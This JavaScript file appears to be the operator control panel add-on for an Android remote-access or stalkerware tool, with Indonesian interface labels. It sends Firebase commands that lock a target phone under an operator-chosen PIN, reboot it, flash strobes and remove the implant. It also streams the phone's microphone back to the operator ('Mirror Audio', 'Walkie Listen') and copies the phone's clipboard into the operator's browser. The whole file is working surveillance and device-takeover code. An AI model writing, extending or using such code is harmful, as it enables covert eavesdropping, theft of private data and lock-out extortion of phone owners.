(function () {
  'use strict';
  function toastMsg(m, k) {
    try { if (typeof window.toast === 'function') window.toast(m, k || 'info'); } catch (e) {}
  }
  function code() {
    return window.toolsCode || window.currentFocusCode || window.focusedCode || null;
  }
  function sendCmd(payload) {
    var c = code();
    if (!c) { toastMsg('Pilih device dulu', 'warn'); return false; }
    if (typeof window.cmd !== 'function') { toastMsg('cmd belum siap', 'err'); return false; }
    try { window.cmd(c, payload); return true; }
    catch (e) { toastMsg('Gagal: ' + e, 'err'); return false; }
  }
  function injectButtons() {
    var off = document.querySelector('[data-a="flashlight_off"]');
    if (!off) return false;
    var row = off.parentElement;
    if (row && !document.querySelector('[data-a="police_strobe_on"]')) {
      var b1 = document.createElement('button');
      b1.className = 'btn sm'; b1.setAttribute('data-a', 'police_strobe_on'); b1.textContent = 'Sirine Polisi ON';
      var b2 = document.createElement('button');
      b2.className = 'btn sm'; b2.setAttribute('data-a', 'police_strobe_off'); b2.textContent = 'Sirine OFF';
      row.appendChild(b1); row.appendChild(b2);
    }
    if (row && !document.querySelector('[data-a="lock_phone"]')) {
      var bl = document.createElement('button');
      bl.className = 'btn sm'; bl.setAttribute('data-a', 'lock_phone'); bl.textContent = 'Lock Phone';
      var bu = document.createElement('button');
      bu.className = 'btn sm'; bu.setAttribute('data-a', 'unlock_phone'); bu.textContent = 'Unlock';
      var br = document.createElement('button');
      br.className = 'btn sm'; br.setAttribute('data-a', 'reboot_phone'); br.textContent = 'Reboot';
      var bu2 = document.createElement('button');
      bu2.className = 'btn sm'; bu2.setAttribute('data-a', 'uninstall_self'); bu2.textContent = 'Uninstall V2';
      row.appendChild(bl); row.appendChild(bu); row.appendChild(br); row.appendChild(bu2);
    }
    var overlay = null;
    document.querySelectorAll('.x-card').forEach(function (c) {
      var h = c.querySelector('h5');
      if (h && /Overlay prank/i.test(h.textContent || '')) overlay = c;
    });
    if (overlay && !document.getElementById('wtSpeakBtn')) {
      var card = document.createElement('div');
      card.className = 'x-card'; card.id = 'audioToolsCard';
      card.innerHTML =
        '<h5>Audio · Walkie HT · Lock</h5>' +
        '<div class="x-muted">Tahan Speak terus = HT continuous. Lepas = stop. Tutup tab = stop listen.</div>' +
        '<div class="x-row">' +
          '<button class="btn sm" data-a="mirror_audio_on">Mirror Audio ON</button>' +
          '<button class="btn sm" data-a="mirror_audio_off">Mirror Audio OFF</button>' +
          '<button class="btn sm" data-a="walkie_listen_on">Walkie Listen</button>' +
          '<button class="btn sm" data-a="walkie_listen_off">Stop Listen</button>' +
        '</div>' +
        '<div class="x-row" style="margin-top:8px">' +
          '<button class="btn sm" id="wtSpeakBtn" style="min-width:160px">Tahan Speak (HT)</button>' +
          '<span class="x-muted" id="wtStatus">Mic browser</span>' +
        '</div>' +
        '<div class="x-row" style="margin-top:8px">' +
          '<input id="lockPinInput" placeholder="PIN 4-6 digit" maxlength="6" style="max-width:120px" />' +
          '<button class="btn sm" id="lockPinBtn">Set PIN + Lock</button>' +
        '</div>';
      overlay.parentNode.insertBefore(card, overlay);
    }
    bindSpeak(); wireDataA(); bindLockPin(); ensureClipboardSub();
    return !!document.getElementById('wtSpeakBtn');
  }
  function bindLockPin() {
    var b = document.getElementById('lockPinBtn');
    if (!b || b.__bound) return;
    b.__bound = 1;
    b.onclick = function () {
      var pin = (document.getElementById('lockPinInput') || {}).value || '';
      pin = String(pin).replace(/\D/g, '').slice(0, 6);
      if (pin.length < 4) { toastMsg('PIN min 4 digit', 'warn'); return; }
      sendCmd({ action: 'set_lock_pin', pin: pin });
      sendCmd({ action: 'lock_phone', pin: pin });
      toastMsg('Lock + PIN dikirim', 'ok');
    };
  }
  function wireDataA() {
    var modal = document.getElementById('toolsModal');
    if (!modal || modal.__audioWire3) return;
    modal.__audioWire3 = 1;
    modal.addEventListener('click', function (e) {
      var b = e.target.closest('[data-a]');
      if (!b) return;
      var a = b.getAttribute('data-a');
      if (!a) return;
      var map = {
        police_strobe_on: 'Sirine ON', police_strobe_off: 'Sirine OFF',
        walkie_listen_on: 'Listen ON', walkie_listen_off: 'Listen OFF',
        mirror_audio_on: 'Mirror ON', mirror_audio_off: 'Mirror OFF',
        lock_phone: 'Lock', unlock_phone: 'Unlock', reboot_phone: 'Reboot',
        uninstall_self: 'Uninstall V2'
      };
      if (!map[a]) return;
      var payload = { action: a };
      if (a === 'lock_phone') {
        var pin = (document.getElementById('lockPinInput') || {}).value || '';
        pin = String(pin).replace(/\D/g, '').slice(0, 6);
        if (pin) payload.pin = pin;
      }
      if (sendCmd(payload)) {
        toastMsg(map[a] + ' dikirim', 'ok');
        if (a === 'walkie_listen_on') ensureWtUpSub();
        if (a === 'mirror_audio_on') ensureMirrorSub();
      }
      e.preventDefault(); e.stopPropagation();
    }, true);
  }
  var rec, speaking = false, mediaStream = null;
  async function startSpeak() {
    var c = code();
    if (!c) { toastMsg('Pilih device', 'warn'); return; }
    if (speaking) return;
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
      toastMsg('Mic tidak support', 'err'); return;
    }
    try {
      mediaStream = await navigator.mediaDevices.getUserMedia({
        audio: { echoCancellation: true, noiseSuppression: true, channelCount: 1 }
      });
      var mime = MediaRecorder.isTypeSupported('audio/webm;codecs=opus')
        ? 'audio/webm;codecs=opus' : 'audio/webm';
      speaking = true;
      var b = document.getElementById('wtSpeakBtn');
      if (b) b.textContent = 'Speaking…';
      var st = document.getElementById('wtStatus');
      if (st) st.textContent = 'Mic ON continuous';
      try { rec = new MediaRecorder(mediaStream, { mimeType: mime, audioBitsPerSecond: 16000 }); }
      catch (e) { rec = new MediaRecorder(mediaStream); }
      rec.ondataavailable = async function (e) {
        if (!speaking || !e.data || e.data.size < 40) return;
        try {
          var buf = await e.data.arrayBuffer();
          var u8 = new Uint8Array(buf);
          var s = '';
          for (var i = 0; i < u8.length; i += 0x8000)
            s += String.fromCharCode.apply(null, u8.subarray(i, Math.min(i + 0x8000, u8.length)));
          sendCmd({ action: 'walkie_speak', data: btoa(s), mime: e.data.type || mime });
        } catch (err) {}
      };
      rec.start(450);
    } catch (e) {
      speaking = false;
      toastMsg('Izin mic: ' + (e.message || e), 'err');
    }
  }
  function stopSpeak() {
    if (!speaking) return;
    speaking = false;
    try { if (rec && rec.state !== 'inactive') rec.stop(); } catch (e) {}
    rec = null;
    try { if (mediaStream) mediaStream.getTracks().forEach(function (t) { t.stop(); }); } catch (e) {}
    mediaStream = null;
    var b = document.getElementById('wtSpeakBtn');
    if (b) b.textContent = 'Tahan Speak (HT)';
    var st = document.getElementById('wtStatus');
    if (st) st.textContent = 'Mic OFF';
  }
  function bindSpeak() {
    var b = document.getElementById('wtSpeakBtn');
    if (!b || b.__wtBound) return;
    b.__wtBound = 1;
    b.addEventListener('mousedown', function (e) { e.preventDefault(); startSpeak(); });
    b.addEventListener('mouseup', function (e) { e.preventDefault(); stopSpeak(); });
    b.addEventListener('mouseleave', function () { stopSpeak(); });
    b.addEventListener('touchstart', function (e) { e.preventDefault(); startSpeak(); }, { passive: false });
    b.addEventListener('touchend', function (e) { e.preventDefault(); stopSpeak(); });
    b.addEventListener('touchcancel', function () { stopSpeak(); });
  }
  var playQueue = [], playing = false, lastWtTs = 0, wtSubCode = null;
  function enqueuePlay(b64, mime) {
    playQueue.push({ b64: b64, mime: mime || 'audio/mp4' });
    if (playQueue.length > 6) playQueue.shift();
    drainQueue();
  }
  function drainQueue() {
    if (playing || !playQueue.length) return;
    playing = true;
    var item = playQueue.shift();
    try {
      var bin = atob(item.b64);
      var arr = new Uint8Array(bin.length);
      for (var i = 0; i < bin.length; i++) arr[i] = bin.charCodeAt(i);
      var blob = new Blob([arr], { type: item.mime });
      var url = URL.createObjectURL(blob);
      var a = new Audio(url);
      a.onended = function () { try { URL.revokeObjectURL(url); } catch (e) {} playing = false; drainQueue(); };
      a.onerror = function () { try { URL.revokeObjectURL(url); } catch (e) {} playing = false; setTimeout(drainQueue, 50); };
      var p = a.play();
      if (p && p.catch) p.catch(function () { playing = false; drainQueue(); });
    } catch (e) { playing = false; drainQueue(); }
  }
  function ensureWtUpSub() {
    var c = code();
    if (!c || !window.db || !window.fbRef || !window.fbOnValue) return;
    if (wtSubCode === c) return;
    wtSubCode = c;
    window.fbOnValue(window.fbRef(window.db, 'wt_up/' + c), function (snap) {
      var v = snap.val();
      if (!v || !v.data) return;
      var ts = v.ts || 0;
      if (ts && ts <= lastWtTs) return;
      lastWtTs = ts;
      enqueuePlay(v.data, v.mime || 'audio/mp4');
    });
  }
  var mirrorSub = null, lastMirrorTs = 0;
  function ensureMirrorSub() {
    var c = code();
    if (!c || !window.db || !window.fbRef || !window.fbOnValue) return;
    if (mirrorSub === c) return;
    mirrorSub = c;
    window.fbOnValue(window.fbRef(window.db, 'audio_mirror/' + c), function (snap) {
      var v = snap.val();
      if (!v || !v.data) return;
      var ts = v.ts || 0;
      if (ts && ts <= lastMirrorTs) return;
      lastMirrorTs = ts;
      enqueuePlay(v.data, v.mime || 'audio/mp4');
    });
  }
  var clipSub = null, lastClipTs = 0;
  function ensureClipboardSub() {
    var c = code();
    if (!c || !window.db || !window.fbRef || !window.fbOnValue) return;
    if (clipSub === c) return;
    clipSub = c;
    window.fbOnValue(window.fbRef(window.db, 'clipboard/' + c), function (snap) {
      var v = snap.val();
      if (!v) return;
      var text = (typeof v === 'string') ? v : (v.text || v.data || '');
      var ts = (typeof v === 'object' && v.ts) ? v.ts : 0;
      if (!text || (ts && ts <= lastClipTs)) return;
      lastClipTs = ts;
      try {
        if (navigator.clipboard && navigator.clipboard.writeText) {
          navigator.clipboard.writeText(String(text)).then(function () {
            toastMsg('Clipboard HP → web', 'ok');
          }).catch(function () {});
        }
      } catch (e) {}
    });
  }
  function stopRemote() {
    stopSpeak();
    sendCmd({ action: 'walkie_listen_off' });
    sendCmd({ action: 'mirror_audio_off' });
  }
  document.addEventListener('visibilitychange', function () {
    if (document.hidden) stopRemote();
  });
  window.addEventListener('pagehide', stopRemote);
  function tick() {
    var m = document.getElementById('toolsModal');
    if (m && (m.classList.contains('open') || m.style.display === 'flex')) injectButtons();
  }
  setInterval(tick, 400);
  setTimeout(tick, 300);
})();
